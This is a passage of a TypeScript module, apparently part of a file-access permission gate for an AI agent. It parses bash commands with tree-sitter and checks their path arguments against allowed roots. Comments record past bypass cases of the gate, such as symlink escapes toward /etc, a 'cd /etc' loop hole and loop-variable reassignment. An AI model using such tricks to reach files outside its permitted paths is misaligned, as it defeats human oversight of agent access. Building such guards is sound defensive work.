import { createRequire } from "node:module";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { allowedReadPaths, allowedWritePaths, pathAwareCommands, SHELL_INTERPRETERS, SCRIPT_INTERPRETERS, codeBodiesWrite, codeBodyOpaque, gitOperandRoles, type CodeBody } from "../config";
import { resolvePathReal, resolvePathLexical, realpathOfResolved } from "./path-analysis";
import { pathWord, mintWord, barLocations, type PathWord } from "./path-word";
import { OPAQUE_VAR_DIR, HOME_TOKEN_RE, expandTilde, expandHomeToken, expandHomeLiterals, under } from "./path-util";
import { isCwdLocalSubstitution, isCwdLocalWord } from "./cwd-local";
import { resolveDelegatedTokens } from "./wrapper-unwrap";
import { classifyArgv0 } from "./argv0-path";
import { homeReassigned, isCwdRelativeWord, isResolvableTarget } from "./cwd-tracking";
import { inlineCodeArgIndices } from "../config/script-operand";
import { writeOperandIndices } from "./write-roles";
import { analyzeBodyRoles, type BodyRoles } from "./body-roles";
import type { ShellAssignment } from "./var-resolution";
import { visibleAssignments } from "./var-resolution";
import { decodeAnsiCEscapes } from "./tokenizer";

// ── Lazy tree-sitter parser ────────────────────────────────────────────────

interface TSNode {
  readonly type: string;
  readonly text: string;
  readonly childCount: number;
  readonly parent: TSNode | null;
  /** Stable node identity within the tree (child(i) wrappers are fresh per call). */
  readonly id: number;
  /** Source position (web-tree-sitter Node.startPosition / endPosition). */
  readonly startPosition: { readonly row: number; readonly column: number };
  readonly endPosition: { readonly row: number; readonly column: number };
  /** Flat source offsets (web-tree-sitter Node.startIndex / endIndex). They are
   *  UTF-16 code units — the same unit String.slice counts, so they index the
   *  original command text directly. */
  readonly startIndex: number;
  readonly endIndex: number;
  child(index: number): TSNode | null;
}

interface TSParser {
  parse(input: string): { rootNode: TSNode; delete(): void } | null;
  delete(): void;
}

let parserPromise: Promise<TSParser> | null = null;

async function initParser(): Promise<TSParser> {
  const { Parser, Language } = await import("web-tree-sitter");
  const req = createRequire(import.meta.url);
  const wasm = req.resolve("web-tree-sitter/web-tree-sitter.wasm");
  await Parser.init({ locateFile: () => wasm });

  const parser = new Parser();
  const bash = await Language.load(req.resolve("tree-sitter-bash/tree-sitter-bash.wasm"));
  parser.setLanguage(bash);
  return parser as TSParser;
}

function getParser(): Promise<TSParser> {
  if (!parserPromise) parserPromise = initParser().catch((e) => {
    parserPromise = null; // Reset so next call retries instead of caching the failure
    throw e;
  });
  return parserPromise;
}

// ── AST helpers ─────────────────────────────────────────────────────────────

/** Node types whose subtrees are not command arguments. */
const SKIP_TYPES = new Set(["heredoc_body", "heredoc_end", "comment"]);
/** Node types that represent a shell word (for command name/argument detection).
 *  Expansion types (simple_expansion $X, expansion ${X:-y}, array_expansion $@)
 *  are words too: their text reaches the path/opaque checks (a bare `cat $X`
 *  must not silently vanish from the argument list). */
const WORD_TYPES = new Set([
  "word",
  "concatenation",
  "string",
  "raw_string",
  "ansi_c_string",
  "simple_expansion",
  "expansion",
  "array_expansion",
]);

/** Strip backslash escapes from a shell word (\X → X for any character). */
function stripBackslashEscapes(text: string): string {
  let result = "";
  for (let i = 0; i < text.length; i++) {
    if (text[i] === "\\" && i + 1 < text.length) {
      result += text[i + 1];
      i++; // skip the escaped character
    } else {
      result += text[i];
    }
  }
  return result;
}

/** Resolve the shell value of an argument node (quote removal, concatenation). */
function resolveNodeText(node: TSNode): string {
  switch (node.type) {
    case "word":
      return stripBackslashEscapes(node.text);
    case "ansi_c_string": {
      // $'...' — decode runtime escapes (\xHH, \NNN, \n, ...) so decoded
      // paths/credentials are visible to path extraction.
      const t = node.text;
      if (t.startsWith("$")) {
        const content = t.endsWith("'") ? t.slice(2, -1) : t.slice(2);
        return decodeAnsiCEscapes(content);
      }
      return t;
    }
    case "raw_string": {
      const t = node.text;
      return t.length >= 2 && t[0] === "'" && t[t.length - 1] === "'"
        ? t.slice(1, -1)
        : t;
    }
    case "string_content":
    case "simple_expansion":
    case "expansion":
      return node.text;
    case "string":
    case "concatenation": {
      const parts: string[] = [];
      for (let i = 0; i < node.childCount; i++) {
        const child = node.child(i);
        if (!child) continue;
        if (node.type === "string" && child.type === '"') continue;
        parts.push(resolveNodeText(child));
      }
      return glueParts(parts);
    }
    default:
      return node.text;
  }
}

/**
 * Glue the parts of a compound word without inventing a longer variable
 * name. Bash reads `$dCHANGELOG` as ONE name, but the AST says the expansion
 * ended at `$d` (`"$d"CHANGELOG.md` = string + word). Concatenating the child
 * texts mints a phantom name (`dCHANGELOG`), so the loop binding is lost and
 * the token can never resolve — the 2026-10-04 unresolved ledger (`for d in
 * glob; do f=$(ls "$d"CHANGELOG.md …)`). Bracing the boundary expansion is the
 * same expansion written unambiguously (`${d}CHANGELOG.md`): every downstream
 * text consumer still sees one token, and the resolver sees the real name.
 * A name that genuinely continues (`$dCHANGELOG` written unquoted) is braced
 * as itself — no change in meaning.
 */
function glueParts(parts: string[]): string {
  let out = "";
  for (const p of parts) {
    if (out && p && /[\w]/.test(p[0])) {
      out = out.replace(/\$([A-Za-z_][A-Za-z0-9_]*|\d)$/, "\${$1}");
    }
    out += p;
  }
  return out;
}

/** Extract arguments (text + source node) from a command node (skip command
 *  name). The node is kept so the caller can tell a multi-line LITERAL
 *  argument (a script body) apart from one that expands at runtime. */
function extractCommandArgPairs(node: TSNode): { text: string; node: TSNode }[] {
  const args: { text: string; node: TSNode }[] = [];
  if (node.type !== "command") return args;

  let seenName = false;
  for (let i = 0; i < node.childCount; i++) {
    const child = node.child(i);
    if (!child) continue;

    if (child.type === "command_name") {
      seenName = true;
      continue;
    }
    if (child.type === "variable_assignment") continue;

    // First word-like child is the command name if no explicit command_name node
    if (!seenName && WORD_TYPES.has(child.type)) {
      seenName = true;
      continue;
    }

    if (WORD_TYPES.has(child.type)) {
      args.push({ text: resolveNodeText(child), node: child });
      continue;
    }

    // A bare number is an argument too, but tree-sitter gives it its own node
    // type. Leaving it out shifts every "the flag's value is args[i+1]" index
    // by one, so `shuf -n 2 FILE` marked FILE as shuf data and dropped it from
    // the path set (same for `grep -e 2 FILE`, `awk -F 2 … FILE`):
    // 2026-10-04 ledger mining. Numeric args are inert downstream —
    // isPathCandidate("2") and isOpaqueValue("2") are both false.
    if (child.type === "number") {
      args.push({ text: resolveNodeText(child), node: child });
      continue;
    }

    // Process substitution (`<(sed -n '/pat/,$p' file)`) feeds a /dev/fd/N
    // pipe to the outer command; its inner command is already visited in
    // `commandNodes` with its own cmdName and nonFileArgIndices. Flattening
    // its inner words into the outer command (`diff`) strips away `sed`/`grep`
    // pattern filtering and turns regexes like `/server-context.cpp/,$p` into
    // bogus outside-base paths (2026-11-29 decisions.jsonl #117).
    if (child.type === "process_substitution") continue;

    // Recurse (e.g., command substitution in args) — the pair keeps the
    // subtree root as its node (runtime-expansion checks walk the subtree).
    for (let j = 0; j < child.childCount; j++) {
      const gc = child.child(j);
      if (gc) for (const text of extractFromNode(gc)) args.push({ text, node: gc });
    }
  }
  return args;
}

/** Extract argument text from a command node (skip command name). */
function extractCommandArgs(node: TSNode): string[] {
  return extractCommandArgPairs(node).map(p => p.text);
}

/** Extract redirect destinations (text + node) from a file_redirect node. */
function extractRedirectPairs(node: TSNode): { text: string; node: TSNode }[] {
  const pairs: { text: string; node: TSNode }[] = [];
  if (node.type !== "file_redirect") return pairs;

  for (let i = 0; i < node.childCount; i++) {
    const child = node.child(i);
    if (!child) continue;
    if (WORD_TYPES.has(child.type)) {
      pairs.push({ text: resolveNodeText(child), node: child });
    }
  }
  return pairs;
}

/** Extract redirect destinations from a file_redirect node. */
function extractRedirectPaths(node: TSNode): string[] {
  return extractRedirectPairs(node).map(p => p.text);
}

/** Recursively collect argument text from an AST node. */
function extractFromNode(node: TSNode): string[] {
  if (SKIP_TYPES.has(node.type)) return [];

  if (node.type === "command") return extractCommandArgs(node);
  if (node.type === "file_redirect") return extractRedirectPaths(node);

  const results: string[] = [];
  for (let i = 0; i < node.childCount; i++) {
    const child = node.child(i);
    if (child) results.push(...extractFromNode(child));
  }
  return results;
}

// ── Path candidate classification ──────────────────────────────────────────

/** Paths that are universally safe and should never trigger checks. */
const SAFE_SYSTEM_PATHS = new Set([
  "/dev/null",
  "/dev/stdin",
  "/dev/stdout",
  "/dev/stderr",
  // Character devices with no user data behind them — `dd if=/dev/zero` names
  // one as an operand, and minting it would put /dev on the prompt for nothing.
  "/dev/zero",
  "/dev/urandom",
  "/dev/random",
  "/dev/full",
]);

const URL_PATTERN = /^[a-z][a-z0-9+.-]*:\/\//i;
const BARE_SLASH_RE = /^\/\/+$/;

/**
 * Statically resolvable variable-path tokens — a closed set (`HOME_TOKEN_RE`
 * / `expandHomeToken`, shared with the cd threading in cwd-tracking).
 */

/**
 * Opaque expansions in path position: $VAR / ${VAR…} / $(…) / backticks.
 * The runtime location is only knowable by executing the shell — fail closed
 * with a marker path outside every allowed dir (→ path approval).
 * Closed-set $HOME/${HOME} is excluded (resolved statically below).
 * Note: single-quoted literal arguments (`cat '$X'`) lose their literalness
 * at the text level and are over-flagged — the safe direction.
 * The parser no longer emits marker PATHS for these — it emits an OpaqueRef
 * (below), which the analysis layer (var-resolution) binds against the
 * command's assignments and the tracked effective cwd.
 */

/** Strip a leading flag (-f=, --file=) so the VALUE is inspected, not the flag. */
function flagValue(arg: string): string {
  return arg.startsWith("-") && arg.includes("=")
    ? arg.slice(arg.indexOf("=") + 1)
    : arg;
}

/** `$` introduces an expansion only when followed by a name char, `{`, `(`,
 *  or a special parameter (@ * # ? ! $ - %). A trailing `$` or a `$` before
 *  punctuation is a bash literal (the `grep 'foo$'` idiom) and carries no
 *  runtime path dependency. */
const DOLLAR_EXPANSION_RE = /\$[\w({@*#?!$%-]/;

/** True when the value is an expansion not resolvable at gate time.
 *  Closed-set $HOME/${HOME} is NOT opaque (it is resolved statically). */
function isOpaqueValue(val: string): boolean {
  if (val.includes("`")) return true; // command substitution — runtime value
  if (HOME_TOKEN_RE.test(val)) return false;
  if (arithOnly(val)) return false;
  return DOLLAR_EXPANSION_RE.test(val);
}

/** True when a token's text carries a runtime expansion or closed-set $HOME
 *  that the parser handles (shared with cwd-tracking's isResolvableTarget). */
export function hasRuntimeExpansionText(val: string): boolean {
  const v = flagValue(val);
  return HOME_TOKEN_RE.test(v) || isOpaqueValue(v);
}

/** Strip every expansion-free `$(( … ))` span from `val`, honoring nested
 *  parentheses inside the arithmetic expression and closing at the first
 *  matching `))` at depth 0. A span containing `$` or backtick is left intact
 *  so its side effect keeps the token opaque. */
function stripArithSpans(val: string): string {
  let out = "";
  let i = 0;
  while (i < val.length) {
    if (val.startsWith("$((", i)) {
      let depth = 0;
      let j = i + 3;
      let closed = -1;
      while (j < val.length) {
        const ch = val[j];
        if (ch === "$" || ch === "`") break;
        if (ch === "(") { depth++; j++; continue; }
        if (ch === ")") {
          if (depth > 0) { depth--; j++; continue; }
          if (val[j + 1] === ")") { closed = j + 2; break; }
          break;
        }
        j++;
      }
      if (closed !== -1) {
        i = closed;
        continue;
      }
    }
    out += val[i];
    i++;
  }
  return out;
}

/** True when the value's ONLY runtime content is arithmetic: an arithmetic
 *  value is a number, it names no location, so the token must not become a
 *  path marker (`head -n +$((MARK+1))`, unresolved ledger 2026-10-14 — a token
 *  that can never converge). The residue decides: if anything is left after
 *  every span — another expansion, or a `/` — the token is location-bearing and
 *  stays opaque (`cat $((i))/a`, `cat $(echo $((n)))/x`). */
function arithOnly(val: string): boolean {
  if (!val.includes("$((")) return false;
  const rest = stripArithSpans(val);
  return !rest.includes("/") && !rest.includes("`") && !DOLLAR_EXPANSION_RE.test(rest);
}

/** Node types whose presence in an argument subtree means the value is
 *  computed at runtime (a literal word/raw_string/ansi_c_string has none). */
const RUNTIME_EXPANSION_TYPES = new Set([
  "simple_expansion",
  "expansion",
  "array_expansion",
  "command_substitution",
  "process_substitution",
  "arithmetic_expansion",
]);

/** True when the argument node's subtree contains a runtime shell expansion. */
function nodeHasRuntimeExpansion(n: TSNode): boolean {
  if (RUNTIME_EXPANSION_TYPES.has(n.type)) return true;
  for (let i = 0; i < n.childCount; i++) {
    const c = n.child(i);
    if (c && nodeHasRuntimeExpansion(c)) return true;
  }
  return false;
}

/**
 * A multi-line LITERAL argument — a script or data body (`node -e '…'`,
 * `python3 -c "…"`), never a path: it spans multiple source lines but has
 * no runtime expansion anywhere in its AST subtree, so its value is fixed
 * at parse time. Text-level checks can't tell a JS template literal's
 * backticks from a shell backtick substitution — the AST can. A multi-line
 * argument that DOES expand at runtime stays opaque (fail closed).
 *
 * Multi-line is judged by the node's row span, not the resolved text:
 * tree-sitter-bash splits a double-quoted string containing escape
 * sequences into multiple child nodes, and the newlines fall into the gaps
 * BETWEEN children, so the concatenated value can lose every newline
 * (2026-09-24 unresolved.jsonl: a node -e body with a JS-regex `\`` and
 * `$/g` minted the whole script as one opaque token → gate stop).
 */
function isMultiLineLiteralArg(node: TSNode): boolean {
  return node.endPosition.row > node.startPosition.row && !nodeHasRuntimeExpansion(node);
}

/** Text-level variant for redirect targets (no node available): a newline
 *  with no `$`/backtick/backslash in the text is a literal script/data body.
 *  Any expansion char keeps the opaque classification (fail closed). */
function isMultiLineLiteralText(text: string): boolean {
  return text.includes("\n") && !/[`$\\]/.test(text);
}

/** A cwd-local bare name: no path separator, ~, expansion, or backtick, and not
 *  a lone `.`/`..` (`..` can escape the cwd). Globs of bare names (*.txt) count. */
function isBareName(w: string): boolean {
  if (w === "." || w === "..") return false;
  return !/[\/$`~]/.test(w);
}

/**
 * A relative in-list word whose expansion cannot leave the runtime cwd:
 * not absolute, not ~/, no `..` segment, no runtime expansion. Globs never
 * match `/`, so `*`/x.ts or `dir/*` stays under the cwd — same bounding as
 * a bare name (the resolver bounds it against the tracked effective base).
 * The 2026-08-31 log case (for f in `*`/halter/index.ts; do cat "$f";
 * done after a cd) degraded to an unresolvable sentinel although the base was
 * known. Quoted words dequote first (a single-quoted glob is a literal
 * relative name — still cwd-local); a double-quoted expansion stays opaque.
 */
function isCwdLocalRelWord(w: string): boolean {
  let t = w;
  const q = w.match(/^(['"])(.*)\1$/);
  if (q) {
    if (q[1] === '"' && /[$`]/.test(q[2])) return false; // expansion inside double quotes
    t = q[2];
  }
  if (!t) return false;
  if (/[`$]/.test(t)) return false; // runtime expansion — location not knowable
  if (t.startsWith("/") || t.startsWith("~")) return false; // absolute / home-pinned
  if (/(^|\/)\.\.(\/|$)/.test(t)) return false; // .. segment escapes the base
  return true;
}

/**
 * True when an absolute directory is under (or is) the session cwd or an
 * allowed read/write root — lexically, or through realpath (symlinked
 * roots). A non-existent directory fails closed.
 */
function underKnownRoots(p: string, cwd: string): boolean {
  const roots = [...allowedReadPaths, ...allowedWritePaths, path.resolve(cwd)];
  const insideRoot = (x: string) => roots.some(r => under(x, r));
  if (insideRoot(p)) return true;
  try {
    return insideRoot(fs.realpathSync(p));
  } catch {
    return false;
  }
}

/**
 * True when an absolute in-list token can only expand inside the cwd or a
 * static allowed path root. Glob chars (*, ?, [) never cross `/`, so the
 * static (non-glob) prefix pins the root every expansion value lives under.
 * Trust is then verified against the REAL filesystem, not just the spelling:
 * a value under a trusted prefix can still escape through a symlink
 * (e.g. /tmp/evil -> /etc), so literal tokens are realpath'ed and glob tokens
 * are expanded (fs.globSync) with every match realpath'ed; anything resolving
 * outside the roots keeps the marker (fail closed).
 * Quoted tokens are unquoted first; a double-quoted expansion, any `..`
 * segment, or a prefix that is neither lexically nor (via realpath) under a
 * root keeps the marker.
 */
function isAllowedRootToken(w: string, cwd: string): boolean {
  let t = w;
  const q = w.match(/^(['"])(.*)\1$/);
  if (q) {
    if (q[1] === '"' && /[$`]/.test(q[2])) return false; // expansion inside double quotes
    t = q[2];
  } else if (/[$`]/.test(t)) {
    return false;
  } else {
    // 3.41 G-d: the proof runs on the tilde-expanded word. `~/.pi/agent/*.log`
    // and its absolute spelling name the same place, and the trust this
    // function establishes is the realpath/glob verification, not the spelling.
    // (The ledger case: a loop over a root-pinned glob written with `~` stayed
    // an unresolvable sentinel although every match verified.) A QUOTED `~` is
    // no expansion at runtime, so it is not expanded here either.
    t = expandTilde(t);
  }
  if (!t.startsWith("/") || t === "/" || /(^|\/)\.\.(\/|$)/.test(t)) return false;
  const globIdx = t.search(/[*?[[]/);
  const prefix = globIdx === -1 ? t : t.slice(0, globIdx);
  const base = prefix.endsWith("/") ? prefix.slice(0, -1) : path.dirname(prefix);
  if (base === "/" || base === "") return false; // the root itself would allow everything
  // Prefix under a root — lexically, or through realpath (symlinked roots).
  if (!underKnownRoots(base, cwd)) return false;
  const roots = [...allowedReadPaths, ...allowedWritePaths, path.resolve(cwd)];
  const underRoot = (p: string) => roots.some(r => under(p, r));
  if (globIdx === -1) {
    // Literal path: verify where it really points.
    try {
      return underRoot(fs.realpathSync(t));
    } catch {
      return true; // doesn't exist yet — the literal stays under the root by construction
    }
  }
  // Glob: expand now and verify every match. (An unmatched pattern passes its
  // literal text through at runtime, which stays under the pinned prefix.)
  try {
    const pattern = t.endsWith("/") ? t.slice(0, -1) : t;
    const matches = fs.globSync(pattern);
    if (matches.length > 4096) return false; // too many to verify — fail closed
    for (const m of matches) {
      if (!underRoot(fs.realpathSync(m))) return false; // symlink escape
    }
  } catch {
    return false; // can't verify (bad pattern, unreadable dir) — fail closed
  }
  return true;
}

/**
 * Body text that can put a value in a loop variable OTHER than the in-list:
 * an assignment (`d=`, `d+=`, `((d++))`), an input command naming it (`read`,
 * `mapfile`, `printf -v`, `unset`, `declare`/`local`/`export`), a nested
 * `for`/`select` over the same name, or `eval` (its payload assigns anything).
 * The loop-cd binding treats the in-list as the complete value set, so any of
 * these makes that claim false — a false positive costs one prompt, a miss
 * makes `cd $d` land somewhere the analysis never sees (measured before the
 * guard: `for d in halter; do cd "$d"; d=/etc; cd "$d"; cat x; done` resolved
 * the read to the in-list dir and auto-allowed it).
 */
function loopVarReassigned(body: string, varName: string): boolean {
  const n = varName.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
  return [
    `(^|[;&|\\n(\\s])${n}(\\+|-|\\*|/|%|\\^|&|<<|>>)?=`, // plain + augmented assignment
    `\\b${n}\\s*(\\+\\+|--)`, // arithmetic assignment
    `\\b(?:read|readarray|mapfile)\\b[^;|\\n]*\\b${n}\\b`, // input into the variable
    `(^|\\s)-[A-Za-z]*v\\s+${n}\\b`, // printf -v name
    `\\bunset\\b[^;|\\n]*\\b${n}\\b`,
    `\\b(?:local|declare|typeset|export|readonly)\\b[^;|\\n=]*\\b${n}\\b`,
    `\\b(?:for|select)\\s+${n}\\s+in\\b`, // nested loop over the same name
    `\\beval\\b`,
  ].some((form) => new RegExp(form).test(body));
}

/**
 * True when `node` sits inside `... | while [IFS=...] read [-r] <varName>; do ... done`
 * where `<varName>` is not reassigned in the loop body and the upstream pipeline
 * feeding `while read` satisfies `isCwdLocalSubstitution` (e.g. `grep -rl pat .`
 * or `find . ...`). Every value read into `varName` is then base-relative.
 */
function enclosingWhileReadCwdLocal(node: TSNode, varName: string): boolean {
  let cur = node.parent;
  while (cur) {
    if (cur.type === "while_statement") {
      let body: string | null = null;
      let readCmd: TSNode | null = null;
      for (let i = 0; i < cur.childCount; i++) {
        const c = cur.child(i);
        if (!c) continue;
        if (c.type === "do_group") { body = c.text; break; }
        if (c.type === "command" && !readCmd) readCmd = c;
      }
      if (body !== null && readCmd && !loopVarReassigned(body, varName)) {
        const cmdName = getCommandName(readCmd);
        if (cmdName === "read") {
          const args = extractCommandArgs(readCmd);
          const vars: string[] = [];
          let flagsOk = true;
          for (const a of args) {
            if (a.startsWith("-")) {
              if (!/^-[rs]+$/.test(a)) { flagsOk = false; break; }
              continue;
            }
            vars.push(a);
          }
          if (flagsOk && vars.length === 1 && vars[0] === varName) {
            const pipe = cur.parent;
            if (pipe && pipe.type === "pipeline") {
              const before = pipe.text.slice(0, cur.startIndex - pipe.startIndex).replace(/\|\s*$/, "").trim();
              if (before && isCwdLocalSubstitution(before)) return true;
            }
          }
        }
      }
    }
    cur = cur.parent;
  }
  return false;
}

/**
 * The in-list words of the NEAREST enclosing for loop that binds `varName`,
 * or null when no such loop exists (a loop binding a different variable is
 * skipped — the reference may bind an outer loop), or when the loop's body
 * writes its own variable (see loopVarReassigned — the in-list then bounds
 * nothing, and the shadowing name makes an outer loop's list equally unusable).
 */
function enclosingLoopInList(node: TSNode, varName: string): string[] | null {
  let cur = node.parent;
  while (cur) {
    if (cur.type === "for_statement") {
      let loopVar: string | null = null;
      const inList: string[] = [];
      let afterIn = false;
      let body: string | null = null;
      for (let i = 0; i < cur.childCount; i++) {
        const c = cur.child(i);
        if (!c) continue;
        if (c.type === "in") { afterIn = true; continue; }
        if (c.type === "do_group") { body = c.text; break; }
        if (!afterIn) { if (c.type === "variable_name") loopVar = c.text; continue; }
        if (c.type === ";") continue; // the `;` before `do` is not an in-list word
        inList.push(c.text);
      }
      if (loopVar === varName) {
        if (inList.length === 0) return null;
        // No body node parsed → cannot prove the value set is the in-list.
        if (body === null || loopVarReassigned(body, varName)) return null;
        return inList;
      }
      // a different (outer/nested) loop variable — keep walking up
    }
    cur = cur.parent;
  }
  return null;
}

/**
 * For a `cd` command whose single target is a loop-bound variable reference
 * (`cd $d` / `cd ${d}` / `cd "$d"` where `d` is bound by an enclosing for loop),
 * return the loop's in-list words so resolveCdTarget can thread a known local
 * base. Null in every other case: not a cd, extra/rejected args (bash would
 * error — no cd runs), `cd -` (OLDPWD), non-variable or substitution targets
 * (the tokenizer may split those anyway), or no binding loop.
 */
function extractLoopCdBinding(n: TSNode): string[] | null {
  if (n.type !== "command") return null;
  // The first child is a command_name node (wrapping the word); arguments
  // are WORD_TYPES — `cd $d` parses $d as simple_expansion, not word.
  const words: string[] = [];
  for (let i = 0; i < n.childCount; i++) {
    const c = n.child(i);
    if (!c) continue;
    if (c.type === "command_name" || WORD_TYPES.has(c.type)) words.push(c.text);
  }
  let ti = 0;
  while (ti < words.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(words[ti])) ti++; // env-assign prefix
  if (words[ti] !== "cd") return null;
  let target: string | null = null;
  let targetCount = 0;
  for (const w of words.slice(ti + 1)) {
    if (w === "--" || w === "-L" || w === "-P") continue;
    if (w !== "-" && w.startsWith("-")) return null; // unexpected flag → cd errors
    target = w;
    targetCount++;
  }
  if (targetCount !== 1 || !target) return null;
  if (target === "-") return null; // OLDPWD — not trackable
  // `cd "$d"` — a fully double-quoted expansion reaches the same value set as
  // the bare word (quoting even keeps braces in a value literal, so the
  // candidate set can only be narrower). A SINGLE-quoted '$d' is a directory
  // literally named `$d`: the loop never binds it, so only `"` is stripped.
  const bare = /^"[^"]*"$/.test(target) ? target.slice(1, -1) : target;
  const m = bare.match(/^\$(\w+)$/) ?? bare.match(/^\$\{(\w+)\}$/);
  if (!m) return null;
  return enclosingLoopInList(n, m[1]);
}

/**
 * A loop-variable reference whose expansions are statically safe paths:
 * `$d` (bare) or `$d/rest` / `${d}/rest` where `rest` is bare — no
 * expansion, ~, backslash, `..` segment, or absolute form — so the value
 * stays where the loop's in-list pins it (cwd-local or an allowed root).
 */
function loopBoundRef(val: string): { name: string; rest: string | null } | null {
  let m = val.match(/^\$(\w+)$/) || val.match(/^\$\{(\w+)\}$/);
  if (m) return { name: m[1], rest: null };
  m = val.match(/^\$(\w+)\/(.+)$/) || val.match(/^\$\{(\w+)\}\/(.+)$/);
  if (m && !/[$`~\\]/.test(m[2]) && !/(^|\/)\.\.(\/|$)/.test(m[2])) {
    return { name: m[1], rest: m[2] };
  }
  return null;
}

/**
 * An opaque expansion in path position, classified for the analysis layer's
 * resolution (var-resolution). Null when the token is not opaque or is
 * statically exempt (a loop-bound reference whose in-list is pinned to known
 * roots — base-independent, every expansion needs no path approval).
 *
 * Kinds (the parser only proves what the token text + loop binding show):
 *  - "pinned": `prefix/$var` (or `${var}`, with an expansion-free tail such
 *    as `prefix/$var/*.ts`) where the in-list is bounded — every expansion
 *    lands under prefixDir (see isBoundedInListWord).
 *  - "cwdLocal": a loop-bound reference whose in-list is cwd-local (bare
 *    names, relative globs, `$(find …)` words) — the value is relative to
 *    the RUNTIME cwd; the resolver must bound it against the tracked
 *    effective base (the old blanket exemption skipped that check entirely
 *    — the `cd /etc && for f in a b; do cat $f; done` hole).
 *  - "loopList": a loop-bound reference whose in-list is all LITERAL words
 *    (no expansion, no glob, no `..`) — the value is exactly one of the
 *    words; the resolver names the concrete words (a `for d in /a /b` over
 *    outside dirs is two concrete outside locations, not an unresolvable
 *    sentinel). For an EMBEDDED reference (`examiner_report_$y.txt`) the
 *    words are the textual substitutions of each in-list word into the
 *    token.
 *  - "opaque": everything else — the resolver may still bind it through the
 *    command's own assignments (`f=x; cat $f`).
 *
 * Note: single-quoted literal arguments (`cat '$X'`) lose their literalness
 * at the text level and are over-flagged — the safe direction.
 */
export interface OpaqueRef {
  /** Dequoted shell text of the token ($f, ${d:-x}, $f/sub, $(find .)…). */
  raw: string;
  /** Index of the segment the token belongs to (-1: unidentifiable). */
  segIdx: number;
  /** segIdx -1: segments whose text contains the token's node text; the
   * resolver takes the worst case across them. */
  candidates?: number[];
  kind: "opaque" | "cwdLocal" | "pinned" | "loopList" | "loopExpr";
  /** kind "pinned": the directory every expansion lands under (realpath'd). */
  prefixDir?: string;
  /** kind "loopList": the literal value of each expansion (in-list word;
   *  for the embedded form, the word substituted into the token). */
  words?: string[];
  /** The token sits in a WRITE operand position (`ln -s src $DST`, `sort -o $F`,
   *  `> $OUT`). A var-initial word has no static prefix, so the parse records no
   *  location for it and the write never reaches `writePaths`; this flag is what
   *  keeps the destination's WRITE role alive through the resolver (otherwise
   *  `ln -s src "$D/$n"` reaches the floor as a plain read miss). */
  write?: boolean;
}

/**
 * A trailing loop reference: `staticPrefix/$var`, `staticPrefix/${var}`, or
 * the same with a tail (`staticPrefix/$var/*.ts`): one reference, everything
 * before it static. The tail (when present) must have no `$`, backtick, or
 * backslash (runtime expansion / escape) and no `..` segment — glob chars
 * and literal segments never cross `/`, so every expansion still lands under
 * the prefix.
 */
function trailingLoopRef(val: string): { prefix: string; name: string } | null {
  const m = val.match(/^(.+)\/\$(\w+)(?:\/(.+))?$/)
    ?? val.match(/^(.+)\/\$\{(\w+)\}(?:\/(.+))?$/);
  if (!m) return null;
  if (m[3] !== undefined && (/[\\`$]/.test(m[3]) || /(^|\/)\.\.(\/|$)/.test(m[3]))) {
    return null; // tail could escape the pin — keep the token opaque
  }
  return { prefix: m[1], name: m[2] };
}

/**
 * An embedded loop reference: exactly one `$var` / `${var}` at any position,
 * everything else an expansion-free static part — `examiner_report_$y.txt`,
 * `logs/${y}-2019.log`. The static part may carry no second `$`, backtick, or
 * backslash (another runtime value), no glob char (the expansion set would be
 * filesystem-dependent), and no `..` segment (could escape the base). In-list
 * words substitute TEXTUALLY into the template, so an all-literal in-list
 * makes every expansion a concrete name (the 2026-09-01 log case:
 * `examiner_report_$y.txt` over `for y in 2019 … 2023` after a tracked cd —
 * gate-stopped although all five names sat inside the known base).
 */
function embeddedLoopRef(val: string): { name: string; before: string; after: string } | null {
  const m = val.match(/^(.*?)\$\{(\w+)\}(.*?)$/s) ?? val.match(/^(.*?)\$(\w+)(.*?)$/s);
  if (!m) return null;
  const staticPart = m[1] + m[3];
  if (/[\$`\\]/.test(staticPart)) return null; // exactly one expansion, no escapes
  if (/[*?\[]/.test(staticPart)) return null; // glob: filesystem-dependent expansion set
  if (/(^|\/)\.\.(\/|$)/.test(val)) return null; // a .. segment could escape the base
  return { name: m[2], before: m[1], after: m[3] };
}

/**
 * An in-list word whose expansion stays under a pinned prefix: non-empty, no
 * expansion (a $-word could name anything), no `..` segment. Globs and
 * embedded `/` stay under the prefix (a glob never crosses `/`; an embedded
 * `/` only goes deeper).
 */
function isBoundedInListWord(w: string): boolean {
  let t = w;
  const q = w.match(/^(['"])(.*)\1$/);
  if (q) {
    if (q[1] === '"' && /[$`]/.test(q[2])) return false; // expansion inside double quotes
    t = q[2];
  }
  if (!t) return false;
  if (/[`$]/.test(t)) return false;
  if (/(^|\/)\.\.(\/|$)/.test(t)) return false;
  return true;
}

/** Strip one outer quote pair (the resolver re-strips; the word must not
 *  carry an expansion inside double quotes). */
function dequoteInListWord(w: string): string | null {
  const q = w.match(/^(['"])(.*)\1$/);
  if (q) {
    if (q[1] === '"' && /[$`]/.test(q[2])) return null;
    return q[2];
  }
  return w;
}

/**
 * An in-list word that IS its own location: a literal path (absolute, ~/, or
 * base-relative) with no expansion, no glob, no `..` segment — a loop over
 * such words visits exactly these paths (the 2026-08-31 log case: `for d in
 * ~/.var/… ~/.local/share/joplin …; do … "$d" …` stopped as "runtime
 * location unresolvable" although every word was right there). Globs stay
 * out: their expansion set is filesystem-dependent (the pinned proof and the
 * allowed-root proof already cover the safe glob shapes).
 */
function isLiteralInListWord(w: string): boolean {
  const t = dequoteInListWord(w);
  if (!t) return false;
  if (/[`$*?[[]/.test(t)) return false;
  if (/(^|\/)\.\.(\/|$)/.test(t)) return false;
  return true;
}

/**
 * Resolve a static prefix that pins the token to a known root: absolute
 * (or ~/), no expansion/glob/`..`, and the prefix directory under the cwd or
 * an allowed read/write root (realpath'd). Returns the resolved directory,
 * or null when the prefix cannot prove containment.
 */
function resolvePinPrefix(prefix: string, cwd: string): string | null {
  if (!prefix) return null;
  if (/[\\`*?\[\]$]/.test(prefix)) return null;
  if (/(^|\/)\.\.(\/|$)/.test(prefix)) return null;
  const t = expandTilde(prefix);
  if (!path.isAbsolute(t)) return null;
  const dir = t.endsWith("/") ? t.slice(0, -1) : t;
  if (!dir || dir === "/") return null;
  if (!underKnownRoots(dir, cwd)) return null;
  return resolvePathReal(dir, os.homedir());
}

/** Segment indices whose text contains the token's node text (worst-case
